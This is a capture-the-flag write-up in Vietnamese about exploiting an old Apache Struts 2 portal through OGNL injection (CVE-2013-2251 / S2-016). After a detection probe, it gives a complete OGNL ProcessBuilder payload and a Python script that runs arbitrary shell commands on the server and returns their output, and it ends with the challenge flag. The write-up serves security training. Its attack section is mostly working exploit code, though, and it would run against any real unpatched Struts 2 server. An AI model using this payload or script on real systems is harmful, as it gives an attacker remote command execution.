# Naval Struts

**Author**: carax49<br>
**Date**: 2026-12-19

## Overview

- Category: Web Exploitation
- Flag format: AJCCBC{...}

## Summary

Portal dùng **Apache Struts 2** đời cũ (URL kết thúc bằng `.action`) và dính **CVE-2013-2251 / S2-016**. Lỗi cho phép OGNL injection qua tiền tố `redirect:` / `redirectAction:`, từ đó gọi `java.lang.ProcessBuilder` để thực thi lệnh hệ thống và đọc flag.

## Solution

### Bước 1: Nhận diện framework

Truy cập trang chủ `http://3.1.224.56:10090/`, các đường dẫn có dạng:

```text
index.action
archive/search.action
archive/view.action?docId=...
```

Header trả về có `JSESSIONID`, đặc trưng của ứng dụng Java chạy trên Tomcat. Kết hợp với đuôi `.action`, có thể xác định portal dùng **Apache Struts 2**.

Trang chủ cũng có comment gợi ý về `/manager/` và file `legacy_tomcat_users.xml.bak`, nhưng hướng khai thác chính là lỗi OGNL của Struts.

### Bước 2: Xác nhận OGNL injection (S2-016)

Gửi payload kiểm tra:

```text
/index.action?redirect:%{7*7}
```

Server trả về:

```http
HTTP/1.1 302
Location: /49
```

Biểu thức `7*7` đã được OGNL thực thi. Đây là dấu hiệu của **CVE-2013-2251 / S2-016**, ảnh hưởng Apache Struts 2.0.0 đến 2.3.15.

### Bước 3: RCE bằng ProcessBuilder và đọc flag

Dùng payload OGNL tạo `ProcessBuilder`, chạy lệnh bằng `sh -c`, đọc stdout và ghi vào response:

```java
redirect:${#a=(new java.lang.ProcessBuilder(new java.lang.String[]{'sh','-c','cat /app/flag.txt'})).start(),
#a.waitFor(),
#b=#a.getInputStream(),
#c=new java.io.InputStreamReader(#b),
#d=new java.io.BufferedReader(#c),
#e=new char[50000],
#d.read(#e),
#matt=#context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse'),
#matt.getWriter().println(#e),
#matt.getWriter().flush(),
#matt.getWriter().close()}
```

Kết quả trả về chứa nội dung `/app/flag.txt` và flag chính thức.

### Script solve

```python
#!/usr/bin/env python3
import sys
import urllib.parse
import requests

BASE = "http://3.1.224.56:10090/index.action"
CMD = "cat /app/flag.txt"


def exploit(cmd: str) -> bytes:
    encoded_cmd = urllib.parse.quote(cmd, safe="")

    # Payload S2-016 (CVE-2013-2251): OGNL + ProcessBuilder
    payload = (
        "?redirect:${"
        "%23a%3d(new%20java.lang.ProcessBuilder(new%20java.lang.String[]{"
        "'sh','-c','" + encoded_cmd + "'"
        "})).start(),"
        "%23a.waitFor(),"
        "%23b%3d%23a.getInputStream(),"
        "%23c%3dnew%20java.io.InputStreamReader(%23b),"
        "%23d%3dnew%20java.io.BufferedReader(%23c),"
        "%23e%3dnew%20char[50000],"
        "%23d.read(%23e),"
        "%23matt%3d%23context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse'),"
        "%23matt.getWriter().println(%23e),"
        "%23matt.getWriter().flush(),"
        "%23matt.getWriter().close()"
        "}"
    )

    r = requests.get(BASE + payload, timeout=40)
    return r.content.split(b"\x00", 1)[0]


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else CMD
    print(exploit(cmd).decode("utf-8", "replace"))
```

Chạy script:

```bash
python3 solve.py
```

Output chứa dòng:

```text
AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}
```

## Flag

```text
AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}
```
